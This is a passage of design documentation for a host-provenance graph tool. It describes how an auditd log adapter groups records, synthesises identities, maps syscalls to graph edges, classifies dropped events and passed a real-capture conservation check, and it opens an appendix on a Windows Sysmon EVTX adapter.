one exception is the `SOCKADDR` tail, which carries lowercase `saddr_fam` and
`path`; the adapter never looks those up, but `path` is close to a name someone
might reach for.

Two assumptions about the format, both held by the capture and neither verified by
the code:

- **The millisecond field is not rescaled.** The digits after the dot are parsed
  as a number, so `.5` would read as 5 ms rather than 500. auditd pads the field
  to three digits, which held on all 135,842 lines; a format that dropped the
  padding would make timestamps wrong by up to 495 ms with nothing failing.
- **A quote inside a quoted value is never escaped**, so a quoted value ends at
  the next matching quote. This holds for auditd, which hex-encodes values
  containing special characters instead.

**Grouping is by audit serial.** One logical event spans several lines sharing the
serial in `msg=audit(SECS.MILLIS:SERIAL)`, and there is no terminator: a group
ends when the serial changes. **A serial that reappears after its group has
closed starts a new group and is counted**; holding groups open to end of input
would trade a bounded memory footprint for completeness on 1.1% of groups, so
the bound is chosen and `reopened serials` makes its cost visible.

**A line may name its machine first.** With `name_format` set, auditd puts
`node=NAME ` before `type=`, and a log that several machines send to can hold their
lines in any order. A serial is one machine's count, so each machine has its own open
group and its own closed serials, and only its own lines end a group. The name runs to
` type=`, since `name_format = user` allows any text. It is compared ignoring ASCII case and
shown as first spelled. A line whose name is empty, longer than 255 bytes or
holds a control character is unparseable: read as a line without a name, it would join its
machine to every other that gave none. No capture with `node=` was available, so this was
checked on built logs, and on the two real captures with names added and their lines
alternated: each gave the events and drops it gives alone, one for one.

Measured group shapes the parser can rely on, **on the fragment basis that rule
produces** (C.1): 26,446 of four records (`CWD+PATH+PROCTITLE+SYSCALL`, the
`openat` shape), 4,210 of six (`+EXECVE`), 607 of five, 494 of one, 286 of two
(`PROCTITLE+SYSCALL`, the `clone` shape), and 193 of the remaining sizes (164 of
three, 27 of seven, 2 of eight) — 32,236 in all.

A one-record group is a **size, not a shape**, and conflating the two is how
this appendix came to describe all of them as standalone `USER_*` records. Of
the 494, **162** are a lone `SYSCALL` line whose companion records fell into
another fragment, **67** are a standalone `USER_*` record, and the remaining 265
are a single `PROCTITLE` (91), `CWD` (65), `PATH` (52), `CRED_*` (36),
`SERVICE_*` (15), `BPF` (3), `EXECVE` (2) or `DAEMON_START` (1) line. Merged
back by serial the histogram reads 26,585 / 4,226 / 606 / 121 / 216 and every
one-record group is then a no-`SYSCALL` group, of which 67 are `USER_*` — but
that is the grouping the adapter deliberately does not use.

### C.3 Identity synthesis

auditd carries no entity identifiers, so every `EntityId` is a 128-bit hash of a
domain string and the key parts. §12.3 records what that cost.

| kind | key |
|---|---|
| `Process` | `hash128("proc", pid, generation)` |
| `File` | `hash128("file", dev, inode)` when a `NORMAL` or `CREATE` `PATH` record carries both — all 35,571 of them on the capture |
| `File`, made on an inode already seen | `hash128("file", dev, inode, made)`, where `made` counts the files made on it since the first |
| `File`, fallback | `hash128("path", name)`, over the completed name (below), reported as `path-only files`, which printed **0** on the capture: the only `PATH` records missing `dev`/`inode` are `nametype=UNKNOWN`, and `target_path` never returns one. The count is of DISTINCT file identities issued from a path, not of the times the branch ran — a file named by twenty events is one — and it is the number persisted as `weakly_keyed_entities`. On a capture that took the branch 0 times the two readings coincide at 0, which is why no published figure moved. The 0.5% in C.1 is a count of records, not of file nodes |
| `NetworkEndpoint` | `hash128("net", addr, port)`, from the decoded hex `saddr` |
| `User` | `hash128("user", auid)`, excluding the unset sentinel `4294967295` |
| `Group` | `hash128("group", gid)` |

**An inode is not a file for good.** Linux gives the inode of a deleted file to a new one,
often the next. So an open that made a file (`O_CREAT`, and `nametype=CREATE`) starts a new
one if its inode was seen before, and what comes after belongs to that file until another is
made. Five real logs held 251 files that shared a node with an earlier one, up to 30 in one
node, and 13 pairs of programs that no file connected were given as connected through one. A
file made unseen still shares the node of the one before it: the log may not record its
making, may give it in pieces, or it was made by a call this adapter does not map.

**On a named machine every one of these is hashed again with its name,** as
`hash128("host", name, id)`, and pid generations are counted for each machine. Nothing
auditd records is unique beyond one machine: a pid, an inode, a uid and `127.0.0.1` all
come again on the next. Lines without a name keep the identities above.

**`(pid, generation)`.** A generation advances when a `clone` group creates a pid
the adapter has already seen; a pid's first creation is not reuse. 102 generations
were counted on the capture.

`exe_path` is populated **only** from `execve` groups. A process legitimately
changes `exe` at every `execve`, which is why 21.5% of pids show more than one, so
populating it from every `SYSCALL` record would make `attr_conflicts` fire on
ordinary fork-then-exec and mean nothing. Restricted to `execve` groups, a
conflict means one pid-generation exec'd two distinct binaries — a genuine
double-exec, or reuse. That is a **weak signal, not a detector**: an earlier draft
treated it as a reuse detector, and the capture disproved that.

`start_ts` stays `None`: auditd does not carry process start time, and
synthesising it from first-seen would make identity depend on where the capture
began. `auid` is preferred over the effective uid because provenance cares who
authenticated. `nametype=PARENT` records are skipped rather than turned into
nodes — they name the containing directory, and admitting them would invent file
nodes for directories, 424 of them on the capture.

**A relative name is completed, or left as it is.** A `PATH` record holds the name the
program gave. Relative to the working directory, it is joined to the `CWD` record of the
same event. Relative to an open directory, `a0` is a number, and the open that returned that
number in the same process says which directory it was. Most are of this kind: 612 of the
661 files first opened by a relative name in a real log of four machines, because systemd
and others open one directory from the next. Joined to the working directory, only 8 of 81
such names were right.

The adapter keeps the directories each process has open, and drops one when:

| | |
|---|---|
| its number is returned by another open, or by `dup` or `fcntl` | the number stands for something else |
| the process starts a program, and it was opened with `O_CLOEXEC` | closed |
| the process id is created again, or makes a call of another architecture | what it has open is not known |
| a serial is missing, or an event lacks what it did | all of that machine's go: the lost event may have replaced any |

The last is what makes the rest safe. With 1% of the events of a real log taken out, about 3%
of the names made this way were wrong without it, and none with it. The kernel numbers its
events in turn, so a loss leaves a gap. An event whose lines come in pieces leaves one too,
which costs a name and never makes one.

`..` is resolved only at the start of a name, since anything before it could be a link.
966 of 966 such steps led to the directory whose inode the log gives. A directory opened
through `/proc/<process>/fd`, `cwd` or `root` is not kept: that name says where a link was, not
where it led. A name longer than 4,096 bytes is not made, and at most 16,384 directories are
kept for one machine.

Checked on three real logs against a script written apart from the adapter: 2,167 of 2,180
names were completed, the other 13 were left as they were, and none was wrong. Nodes, edges
and drops did not change.

### C.4 The mapping

Syscall numbers are **x86_64**. A `SYSCALL` record that names another
architecture is refused rather than read against this table; a record with no
`arch=` at all keeps a legacy x86_64 assumption. See `Known limits`.

| group | condition | edge | direction |
|---|---|---|---|
| `execve`, `execveat` | success, a `NORMAL` or `CREATE` `PATH` record | `Exec` | binary → process |
| `clone`, `clone3`, `fork`, `vfork` | success, child pid in `exit` | `Spawn` | parent → child |
| `openat`, `open` | access mode `O_RDONLY` or `O_RDWR`, and the group created nothing | `Read` | file → process |
| `openat`, `open` | access mode `O_WRONLY` or `O_RDWR` | `Write` | process → file |
| `openat`, `open` | `O_CREAT` **and** the `PATH` record says `nametype=CREATE` | `Create` | process → file |
| `unlink`, `unlinkat` | success, a `DELETE` `PATH` record of anything but a directory or a socket | `Delete` | process → file |
| `rename`, `renameat`, `renameat2` | success, a `CREATE` `PATH` record of anything but a directory or a socket | `Rename` | process → file |
| `rename`, `renameat`, `renameat2` | success, and it replaced a file | `Delete` | process → the replaced file |
| `link`, `linkat` | success, a `CREATE` `PATH` record | `Link` | process → file, under both names |
| `chmod`, `fchmod`, `chown`, `fchown`, `lchown`, `utime`, `utimes`, `fchmodat`, `fchownat`, `futimesat`, `utimensat` | success, a `NORMAL` `PATH` record of anything but a directory or a socket | `ChangeAttributes` | process → file |
| `kill`, `tgkill` | success, and `a0` is one process that is not the caller | `Signal` | process → process |
| `connect` | INET family, and success or `EINPROGRESS` | `Connect` | process → endpoint |
| `setuid`, `setreuid`, `setresuid` | success, and the effective uid is not `-1` | `RunsAs` | user → process |
| `setgid`, `setregid`, `setresgid` | success, and the effective gid is not `-1` | `RunsAsGroup` | group → process |
| any record type beginning `USER_` — the capture carries `USER_START` (17), `USER_ACCT` (17), `USER_END` (17), `USER_CMD` (15), `USER_AUTH` (1) | no `SYSCALL` record in the group, `auid` set, and the inner `msg` not a refusal | `RunsAs` | user → process |

**The three acts are read the same way CDM's are,** and the kinds are the model's own, so
a graph does not say which log it came from. Three calls of those families are named and
not read, each for a reason the report gives: `fchmod`, `fchown` and `futimesat` name a
descriptor, and the kernel writes a `PATH` record for one only where it can resolve the
name, so one without is an outbound side the log never gives; `tkill` names a thread, which
is not a node this model has; and a signal to `0` or a negative pid is sent to a process
group, which is not one entity. A signal a process sends itself -- `raise`, which glibc
issues as `tgkill` -- is a gap, since a loop on one node is not a path any answer follows,
which is the reading that leaves CDM's `EVENT_FLOWS_TO` unread.

The two captures these were written against hold none of these calls: their rules watch
`openat`, `execve`, `connect` and the clone family, and nothing else. Their build reports
are identical before and after, which is what a change that reads more of a log should do
to a log that has none of it.

**A rename has a `DELETE` record for the old name of what it moved as well,** and that file
goes on under the new one, which has a `CREATE` record. So the file that is gone is the one
with a `DELETE` record and no `CREATE` record for its inode. A rename that lost its `CREATE`
record gives no edge and is damage, since both files would look deleted. The old and the new
name are each completed from their own directory, `a0` and `a2`, and the file keeps both.
Two files that a call exchanged are both renamed; if their directories differ, their
names stay as the log has them, since it does not say which file was in which.

The renaming or deletion of a directory, which has no node, is a gap, `rmdir` included. After
a renaming all open directories are forgotten (C.3), since any may be inside it. The files in it
keep the names they were seen under. A socket is damage: its node is keyed by its
name, not its inode.

Checked on three real logs against a script written apart from the adapter: all 143 files that
were deleted or replaced have their edge, 142 on the right node. The other was made by an
event whose lines come in pieces, so its node is that of the file before it (C.3). No other
edge changed. The same was done for the 150 renames in them, all of files: each has its edge,
and `path:` finds each file by both names, where it found nine by both before.

**The effective id is the identity, for the uid and the gid alike.** `setuid(uid)`
carries it in `a0`; `setreuid(ruid, euid)` and `setresuid(ruid, euid, suid)`
carry it in `a1`, because `a0` is the REAL uid and does not govern privilege —
reading `a0` would name the wrong identity on exactly the calls that drop
privilege asymmetrically. An argument of `-1` means "leave this id alone" and
reaches the log as `ffffffff`; where the effective uid is unchanged nothing was
lost, so the group is a gap rather than damage. The transition is the edge and
never an attribute on the process: a process that changes uid is what
`attr_conflicts` exists to catch, which is the same reason `exe_path` is written
only at exec. `setgid`, `setregid` and `setresgid` take the same reading:
`a0` for `setgid` and `a1` for the other two, `-1` a gap, and the edge is a
`RunsAsGroup` from a `Group` node. They were recognised and unrepresentable
while §4's `NodeKind` carried `User` with no group, and were named as such
rather than left in the `unmapped syscall` bucket, on the same principle as a
unix sockaddr that names nothing. (That example was a unix-socket `connect`
until format 10 gave the named case a node, which is the second time this
principle has outlived its exemplar — the first was this very gid transition.)
`setfsuid` and `setfsgid` stay
unmapped with every other syscall: they change the identity used for file-access
checks alone, not the identity the process acts under, so a `RunsAs` would
overstate them.

The `RunsAs` row is the record-type **prefix** `USER_`, which is the only rule
the code has, and the five types listed are what the capture happened to carry.
Writing it as a closed list of types is what let this table claim `RunsAs` for
`CRED_REFR` and `CRED_DISP`, which the prefix does not match and which the code
has therefore never mapped, while omitting `USER_AUTH`, which it does map and
which `map.rs`'s own tests exercise.

**The `CRED_*` family stays unmapped, and that is a decision, not an
oversight.** A `RunsAs` edge asserts that a user ran a process, and the model
dates an edge to the instant of the record that produced it. Emitting one on
credential **disposal** (`CRED_DISP`, 17 records) or **refresh** (`CRED_REFR`,
16) would date that relationship to the moment it ended or was renewed rather
than the moment it began, and this project does not place an edge it cannot
time correctly. `CRED_ACQ` (3 records) is the one with a defensible claim to
being a session start, and it is rare enough and uncertain enough to stay
unmapped and stated. All 36 are counted as damage, and C.5 says so and says
what they attribute.

An `O_RDWR` open therefore emits **both** `Read` and `Write`; `Known limits` says
why. A creating open emits `Create` and suppresses the `Read` at every access
mode, because a file this open brought into existence has no prior content, so an
edge saying it influenced the process would invent a flow. The flag classes in
C.5 are tested first and in order — `O_TMPFILE`, then `O_DIRECTORY`, then an
invalid access mode — and each of those ends the group before any edge is built.

`openat(dirfd, path, flags, mode)` keeps its flags in `a2`, but
`open(path, flags, mode)` keeps them in `a1` and `a2` is the creation mode:
reading `a2` there would take mode `0666` for `O_RDWR` and invent a `Write`.

`RunsAs` is `(User, Process)` in §4 and CDM maps `EVENT_CHANGE_PRINCIPAL` the same
way, so the direction is consistent across adapters.

**CADETS reads the same transitions now, and they are most of what it says about
identity.** An `EVENT_CHANGE_PRINCIPAL` in E3 and E5 names the process on both
sides -- its `predicateObject` is the subject -- so the identity it moved to is in
the event's properties and nowhere else: the call is in `name` (`aue_setuid`,
`aue_seteuid`, `aue_setgid`, `aue_setegid`, `aue_setreuid`, `aue_setregid`,
`aue_setresuid`, `aue_setresgid`) and the new id is a string property beside it.
Until that was read, E3 dropped 63,531 of them and E5 389,354, each reported as
`EVENT_CHANGE_PRINCIPAL on Process`.

**The effective id is the one taken**, which is the rule C.4 states for the same
syscalls on the auditd side: `setuid` has one argument, and `setreuid` and
`setresuid` keep the effective id in the second, because the real id does not
govern privilege and reading it would name the wrong identity on exactly the
calls that drop privilege asymmetrically. So `arg_euid` is read for
`aue_setresuid` and `arg_egid` for `aue_setresgid`, and the real and saved ids
beside them are left. A `return_value` other than `0` moved no identity, as a
failed syscall does not for auditd, and an id of `-1` is one the call
deliberately left alone: both stay unmapped and keep being counted where they
were.

The identity a CHANGE names has no record of its own, so its node is derived from
the id and scoped to the host as every uuid is, with the uid and gid domains kept
apart -- uid 5 and gid 5 are two identities, as they are for auditd.

**A subject names the identity it was started under, and that is the other half.**
Every `Subject` in E3 and E5 carries a `localPrincipal`, the uuid of a `Principal`
record, and a principal carries the uid and often the name. A transition alone
answers for a process that changed identity and says nothing about one that never
did, which is most of them: E3 had 32,966 `RunsAs` edges for 74,142 processes, so
the question asked of a process first went unanswered for 56% of them. Each
subject is now an edge from the user it runs as, at the subject's own start time,
which is a real time and not an invented one -- the reason membership from
`groupIds` is still not read.

**The edge is made to the identity the uid IS,** through the same derivation a
change uses, and not to the principal record's own uuid. A principal record is an
entity like any other and would otherwise be a second node for the same user, so a
process that started as one user and became another would reach three nodes where
there are two. Taking the uid joins them, and E3's user count is unchanged at 20
with 73,849 more edges. The name travels with it, which is the only place a CADETS
identity gets one: a change carries no name at all.

Three things the subject's record can fail to give, each counted where it is
dropped rather than guessed: a principal no record defines, a principal with no
readable uid (**6** in E3), and a start time of zero or less (**332** in E3,
**5,404** of the 13,655 subjects in E5's first file). A time at or before the epoch
is not a time, and an edge carrying one would precede every real edge, which is the
same reading `EVENT_*` records get. A subject that names no principal at all
asserts nothing -- CDM makes the field optional for a subject whose owner was not
known when it was reported -- so it is the entity record pass one already read and
no dropped edge.

### C.5 Drop classes

§5's distinction decides each case, and §12.2 records that measurement rather than
reasoning is what applied it correctly. A **gap** lost no causal edge, so it
attributes nothing and severs nothing. **Damage** lost one, so it attributes to
whatever entities are still known, with a `Severed` direction.

Gaps: a failed syscall (`success=no`, 180 measured, except a `connect` returning
`EINPROGRESS`); an `O_DIRECTORY` open (2,654, the 2,655 of C.1 less the one
`O_TMPFILE`); the deletion of a directory; an unset `auid`, where there is no
login user to attribute; a `USER_*` record whose inner `msg` carries a refusal
(`res=failed`), where the authentication was refused so no session existed to
assert.

Damage: a header timestamp outside the representable range; a group with no
`SYSCALL` record and no `USER_*` record either — **397** on the capture, out of
the 464 with no `SYSCALL` record at all, the other 67 being `USER_*` records that
map; an unmapped syscall (`sendto`, 11 occurrences); the renaming or deletion
of a socket (C.4); a `connect`
whose sockaddr is neither INET nor a NAMED unix socket — format 10 gave the
named case a node (§12.2), leaving an autobound or unnamed sockaddr, which has
no identity to issue, and any other family; an `O_TMPFILE` open (1 measured), which creates and writes an
anonymous file no `File` node can name; an invalid access mode `O_ACCMODE == 3`
(0 measured); and
any group whose `PATH` record, flags, pid or child pid is missing where the
mapping needs it. An unknown record *type* is skipped as a line and the group
survives.

**The `CRED_*` family is part of that 397 and is called out because C.5 claims
to enumerate the drop classes.** `CRED_DISP` (17), `CRED_REFR` (16) and
`CRED_ACQ` (3) each form a standalone group with no `SYSCALL` record, so all 36
land in the class above and carry a user-to-process association this adapter
does not map, for the reason C.4 gives. An unlisted class would make that
enumeration false, which is the same argument that promoted `O_ACCMODE == 3`
into this list.

The class now **attributes wherever it can**, which it did not until this round:
the pid is read from the first record in the group that carries one, and the
loss is marked `Severed::Inbound`, because a lost `RunsAs` has the process as its
destination. Measured on the capture, **52 of the 397** carry a readable pid —
all 36 `CRED_*`, 15 `SERVICE_*` and one `DAEMON_START` — and the other 345 are
lone `PATH`, `PROCTITLE`, `CWD`, `BPF` or `EXECVE` fragments with no pid field
anywhere in the group, so their attribution stays empty, which is honest rather
than silent (`Known limits` 8). The effect on the capture is `severed nodes`
65 → 69 and `unattributable drops` 14 → 30, with every conservation identity
unchanged.

Each class is counted under its own reason string and printed beside the
`IngestReport`, so no change to `IngestReport` is needed for the adapter's private
counts. Both classes reach the model as `SourceError::UnsupportedRecord`, the only
variant carrying `Attribution`, so the summary prints the `gaps` and `damaged`
split from `AuditdCounts` and says in a `note:` line that `events unsupported`
conflates them. §12.4 is why that is a reporting matter, not a model one.

### C.6 Running it

    aetia build path/to/audit.log --source auditd -o auditd.aetia

`--schema` is refused rather than ignored, `--limit` caps framed lines, and
`--strict` has one live effect (§7). The summary on a
synthetic twelve-line trace, elided:

```
nodes: 7   edges: 7
node kinds: Process 2   File 3   NetworkEndpoint 1   User 1
edge kinds: Exec 1   Spawn 1   Write 1   Read 1   Create 1   Connect 1   RunsAs 1
auditd: lines: 12   unparseable: 0   grouped: 12
groups: 7   mapped: 6   gaps: 1   damaged: 0   reopened serials: 0
path-only files: 0   pid generations: 0
timestamp range: 2026-11-18T11:06:40.123000000Z .. 2026-11-18T11:06:46.000000000Z (...)
events seen: 8   mapped: 7   dropped: 0   malformed: 0   unsupported: 1
  unsupported events: 1 x syscall 257 failed (success=no)
```

The block above is the `--no-dedupe` form, which is what the pinning test
builds. A bare `aetia build` collapses by default (§7), so its summary also
carries the `EDGES DEDUPLICATED` line (§5). On this trace nothing
actually collapses — the `edge kinds:` line above shows seven edges of seven
distinct kinds, so no two of them can share all four fields — which is why
`edges: 7` is unchanged and that line is the only difference. The line is
printed because the collapse ran, not because it removed anything (§5).

That block order, those labels and that inner spacing are a contract, so they
are pinned byte for byte: `the_whole_auditd_summary_is_pinned_byte_for_byte` in
`crates/aetia-cli/tests/auditd_build.rs` asserts the whole summary of
`auditd_clean_trace`, as `the_whole_cadets_summary_is_pinned_byte_for_byte`
does for the other arm. The block above is an illustration of the shape, with
one extra failed open so a gap is visible; the test is the authority.

Read the `auditd:` and `groups:` lines first. They carry this adapter's two
conservation identities — `mapped + gaps + damaged == groups` and
`lines == unparseable + grouped` — and both hold on a partially consumed pass as
well as a complete one, which is why the summary prints `INCOMPLETE` when the
event stream was not read to the end. A reversed `timestamp range` means rotated
files were concatenated newest-first. A range reported as `none` means no group
had a representable timestamp; it is never printed as `0 .. 0`, which would read
as a measured instant.

### C.7 The real-capture gate

Like §10's CADETS gate this is a documented manual gate, never part of CI, because
the capture is private and uncommitted. Its assertion is **conservation**: every
input line is either unparseable or inside a group, and every group is mapped, a
gap, or damage, with no residue. Synthetic fixtures cannot provide that property,
and it is the strongest single check real data buys.

**Status: executed, and re-verified at commit `a0a1d7f` on 2026-12-01.** The
capture it ran against is the one C.1 describes and is the evidence base for
this whole appendix. Both conservation identities hold exactly:

```
auditd: lines: 135842   unparseable: 0   grouped: 135842
groups: 32236   mapped: 28741   gaps: 2829   damaged: 666   reopened serials: 343
```

> **This gate has NOT been re-run since format 10.** The counts above were
> taken when a named unix-socket `connect` was damage; that case is now an
> edge (§12.2), so `mapped` should rise and `damaged` should fall by the
> number of named unix connects among the 195. The conservation identities
> themselves are unaffected in form — every line still lands in a group and
> every group is still mapped, a gap, or damage — but the counts above are
> stale until the gate runs again, and nothing in this appendix has been
> adjusted to predict them.


`lines == unparseable + grouped` → 135,842 = 0 + 135,842.
`mapped + gaps + damaged == groups` → 28,741 + 2,829 + 666 = 32,236.

No residue, on either. It yields 5,710 nodes and 29,150 edges across seven edge
kinds, with `path-only files: 0` and 102 pid generations — the same figures C.1
records, so the adapter's behaviour on this input has not moved. (On 2026-12-29 it gave 5,809
nodes and 29,199 edges: unix sockets have nodes since format 10, and since `auditd-0.3` 94 files
no longer share the node of an earlier file with the same inode.)

The runbook below is kept because the gate is repeatable and because a reader
reproducing it needs the rules; it is **not** a statement that the gate is
pending. This status line exists because its absence misled a reader of this
document into concluding exactly that.

**A second capture, 2026-12-02, and conservation holds on it too.** A second
log was taken from the same VM in a different state — busier, 27 minutes rather
than 7.4, 38,540,007 bytes over 147,171 lines, `lost 0`, kernel 6.8.0-149 on
x86_64. It is an independent input: different day, different workload, nothing
in common with the first but the host.

```
auditd: lines: 147171   unparseable: 0   grouped: 147171
groups: 37506   mapped: 32328   gaps: 3901   damaged: 1277   reopened serials: 729
```

`lines == unparseable + grouped` → 147,171 = 0 + 147,171.
`mapped + gaps + damaged == groups` → 32,328 + 3,901 + 1,277 = 37,506.

**No new drop reason appeared.** Every reason this capture produced was already
in the taxonomy the first one established; one reason present in the first
(`unmapped syscall 44`) is absent from the second, and nothing is new in the
other direction. So the gate's assertion now rests on two independent captures,
69 MB combined, with no residue on either and a drop vocabulary that did not
need widening to describe the second.

Two things this capture adds that the first could not. Its 15 pid generations
are the first **naturally occurring** pid reuse measured here — the first
capture's 102 were forced by shrinking `kernel.pid_max`, as the runbook below
describes. And its `backlog_limit` read 8192 while the rules file asks for
16384, confirming for a second time the warning below that `-b` in a rules file
may not take effect; `lost 0` says it did not matter at this rate.

**C.1's figures are not restated from this capture and do not change.** Every
measurement in this appendix other than the paragraph above is from the first
capture, which remains the evidence base; the second is a conservation check,
not a second derivation. It is likewise private and git-ignored. A capture that
set out to broaden coverage did not: its network and exec counts came in
*below* the first capture's, so it is recorded for what it establishes —
conservation on independent input — and not as a richer specimen.

Capture runbook, on a throwaway VM. A `read`/`write` rule is **deliberately
absent**: `-F dir=` cannot match fd-bearing syscalls, so it produces nothing.

```
-D
-b 16384
-a always,exit -F arch=b64 -S execve,execveat -k aetia_exec
-a always,exit -F arch=b64 -S clone,clone3,fork,vfork -k aetia_fork
-a always,exit -F arch=b64 -S connect -k aetia_net
-a always,exit -F arch=b64 -S openat,open -F success=1 -k aetia_open
-a always,exit -F arch=b64 -S unlink,unlinkat,rename,renameat,renameat2 -F success=1 -k aetia_file
```

The two private captures were made without the last line, so they hold no deletion.

Load with `augenrules --load`, then verify with `auditctl -l`. `-b` in a rules
file may not take effect — a capture reported `backlog_limit 8192` regardless — so
confirm `lost 0` afterwards rather than assuming the limit applied. Broad `openat`
auditing produces roughly **4 MB per minute** — measured at 4.07 on this
capture, 30,299,824 bytes over a 446-second span — so expect rotation about
every **two minutes**: four rotated files over that span is one rotation per
≈1.9 minutes. Concatenate `audit.log.N` oldest-first. To force pid reuse, which
does not occur naturally in a short capture, lower `kernel.pid_max` temporarily
and spawn past it.

### Known limits of this adapter

None of these is a defect. All of them would mislead a reader if left unsaid.

1. **Every open-derived edge is access *intent*, not observed I/O.** `read` and
   `write` cannot be audited by path and auditing them unconditionally is
   unusable, so the adapter reads the open's flags and infers direction. A `Read`
   edge is **not** evidence that bytes moved. It is also why an `O_RDWR` open
   emits both `Read` and `Write`: given that the whole mapping reads intent,
   emitting one half of a declared pair is arbitrary and less faithful than
   emitting both. Measured: 179 `O_RDWR` against 836 `O_WRONLY` and 23,309
   `O_RDONLY`.
2. **Syscall numbers are x86_64-only, and a record that says otherwise is
   refused.** On aarch64, 56 is `openat` rather than `clone`, so reading a
   foreign record against this table would not fail — it would emit a
   confidently wrong `Spawn` with a child pid taken from `exit`. The guard is
   therefore a refusal and not a translation: `arch=` is compared against
   `AUDIT_ARCH_X86_64` before the syscall number is read, and anything else,
   including a value this adapter cannot parse or does not recognise, is
   counted as damage with a reason naming what it saw. What remains is the
   **absent** case: auditd always writes `arch=`, and a record without it is
   still read as x86_64, which is a legacy assumption rather than a verified
   architecture (`limitations.md`). The capture is x86_64 throughout, so these
   figures exercise the accepting path only.
3. **Pid reuse is mitigated, not cured.** A generation advances only when a pid
   the adapter has already seen is created again, so a reused pid whose creation
   was never observed stays collapsed, and `exe` cannot detect it because a
   process legitimately changes `exe` at every `execve` (21.5% of real pids show
   more than one). Measured: 102 generations on the capture.
4. **The UTF-8 requirement is whole-file and all-or-nothing.** The input is read
   with `read_to_string`, so one invalid byte anywhere discards the entire input,
   and it is the one drop in this adapter that reaches no counter and names no
   position. Failing loudly is still right, since lossy decoding would silently
   corrupt field values, and it is moot for the input that matters: 0 non-ASCII
   bytes in 30,299,824. The same read sets the memory ceiling, roughly 30 MB
   resident for the measured capture. That describes a read build; a followed
   or streamed build validates UTF-8 per line instead (`limitations.md`).
5. **A quoted value is never searched for fields.** Double-quoted values measured
   zero key-like tokens in 539,172 quoted fields, because auditd hex-encodes
   values with special characters instead. Single-quoted `msg='…'` regions on
   `USER_*`, `CRED_*` and `SERVICE_*` records do carry their own `op=`, `acct=`
   and `res=` pairs — 118 of 118 contain spaces and key-like tokens — so the scan
   skips quoted spans and the `USER_*` refusal check reads `res` by a second
   lookup *inside* the extracted `msg`.
6. **What is kept for the life of a read is not bounded.** The drop-reason map's
   cardinality is bounded only by the input line count; `map.rs` bounds the values
   interpolated into a reason. The serials of closed groups are kept for each
   machine, so that `reopened serials` is exact, as the unbroken ranges they form.
   The kernel numbers events in turn, so the 31,893 distinct serials of the capture
   are one range, and never more than three on the way. An earlier version kept
   one entry for each serial, on the belief that a bound had to cost the exact count.
   That took 51 MiB for a million events under `--follow` or over a stream, where the
   input is not resident and can run indefinitely. A log with a gap after every serial
   still costs an entry for each. A machine costs more than either, about 930 bytes,
   and nothing in a log bounds how many it names; its identity table is made only
   once it has something to key, which a log naming two million machines and mapping
   nothing measured at 477 MiB less. The report's `retained:` line prints the
   machines, the serials, the ranges and the size of the reason map. `reopened serials` is a different
   measurement and no proxy for any of them: serials that never repeat give zero
   reopens, and interleaved serials give more reopens than there are serials.
7. **`AuditdCounts` describes however much of the iterator was consumed**, with
   `drained` saying whether that was all of it. A partially consumed pass is
   internally consistent — `mapped + gaps + damaged == groups` still holds — so
   conservation alone cannot detect an undercount, which is why the flag exists.
8. **A non-contiguous group fragment usually attributes nothing.** Its `SYSCALL`
   line is in another group, so unless some record in the fragment carries a
   `pid` of its own there is no entity to name and a lost edge cannot be
   attributed even though it was lost. C.5 says which do: 52 of the 397
   no-`SYSCALL`, no-`USER_*` groups on the capture carry a readable pid, 345 do
   not. Measured: 212 distinct serials reopened, producing 343 reopen events.
9. **An out-of-range header timestamp is damage, not a gap**, and the range fields
   report the first and last *representable* timestamp in file order, not the
   minimum and maximum.
10. **Timestamps are exact to the millisecond and no finer**, and the representable
    range ends in the year 2262. Both are stated in §4, where a reader comparing
    one adapter's graphs with another's will look. The millisecond bound is
    auditd's own, not the model's: §4 says what each adapter carries.
11. **`--schema` is refused, not ignored.** `--limit` bounds framed lines,
    whether the log is read once, followed or streamed. Stated in §7.

---

## Appendix D. The Windows Sysmon adapter

The operational runbook and the binding record for `aetia-sysmon`, kept here for
the reason Appendices A and C are. §12 is what the second adapter established
about the substrate; this appendix is the third adapter, and
[`sysmon-run.md`](sysmon-run.md) has its two real-data runs.

### D.1 Evidence base, and the dependency decision

The adapter reads native `.evtx` files, the finished Windows event log a Sysmon
installation writes. It does not read a live channel; streaming is §11.

It evaluates against one file of the EVTX-ATTACK-SAMPLES corpus (50 records),
which is third-party, GPL-licensed and gitignored, so no `.evtx` is committed
and the reader has no fixture of real data. `aetia-fixtures` writes `.evtx` files
of its own for the tests. The 60 files of the corpus that were
inventoried (it is 278 on disk) were checked for event IDs; that inventory is why the event-ID scope below is what
it is (D.5).

**The dependency gate in §11 is resolved by the rule §3 already stated, not by
an exception to it.** `aetia-cadets` depends on `apache-avro` to read CDM;
`aetia-auditd` depends on nothing and hand-parses text. The split is by format
shape: a binary structured format gets a parser and line-oriented text does not.
EVTX is chunked binary XML with template definitions and substitution arrays, a
format and not a file that can be scanned. Two alternatives were weighed and
rejected. Reading an XML or JSON *export* needs no dependency, but then the
input is a derived artifact whose fidelity depends on export flags the adapter
never sees, and a provenance tool that cannot say what happened between the log
and its input argues against itself. Hand-rolling the parser means chunk
headers, template expansion and checksum validation, where a parsing bug is a
silently wrong graph and not a loud refusal, the wrong failure mode here.

So the adapter takes **`evtx` 0.17 with `default-features = false`**, and the
claim worth checking is how much that costs:

    aetia-sysmon v0.2.0
    ├── aetia-model v0.2.0
    ├── evtx v0.17.0
    ├── serde_json v1.0.151
    └── thiserror v2.0.20

The two workspace crates read `v0.2.0` because that is the version the tree was
taken at. One version covers every crate here and a release moves them together,
so the string dates the measurement and the shape above it is what the claim is
about.

`serde_json` and `thiserror` were already workspace dependencies, so `evtx` is
the one new direct dependency. It is not a small one: `aetia-sysmon`'s normal
dependency graph is 53 crates including itself and `aetia-model`, against 13
for `aetia-auditd`, and the difference is `evtx`'s own tree (a SIMD JSON
serializer, a time library, a text-decoding crate and their dependencies). The
count is from a Windows host and includes Windows-only crates, so it is a bound
and not a portable figure. `reader.rs` is the only module that names `evtx`, so
the dependency stays behind one seam, and the rest of the adapter works on
`serde_json::Value`.

`evtx` enables `serde_json`'s `preserve_order` feature, and Cargo unifies
features across the workspace, so adding it changed the key order of every
`Value`-based JSON document the CLI prints, which had been alphabetical only as
an accident of the dependency graph. That is why `aetia-json` exists: query and
inspect output and the bench baseline render through it, and a test fails if any
other crate pretty-prints a `Value` without it. No emitted document changed.

No change was needed to `aetia-model`, `aetia-graph` or `aetia-query`. The
adapter is `Source`, `Event`, `EntityRef` and the declared fidelity counters,
unchanged.

### D.2 Reading

`reader.rs` opens each file and yields one JSON value per record. A record the
parser cannot read is counted as `unreadable` and the iterator continues. That
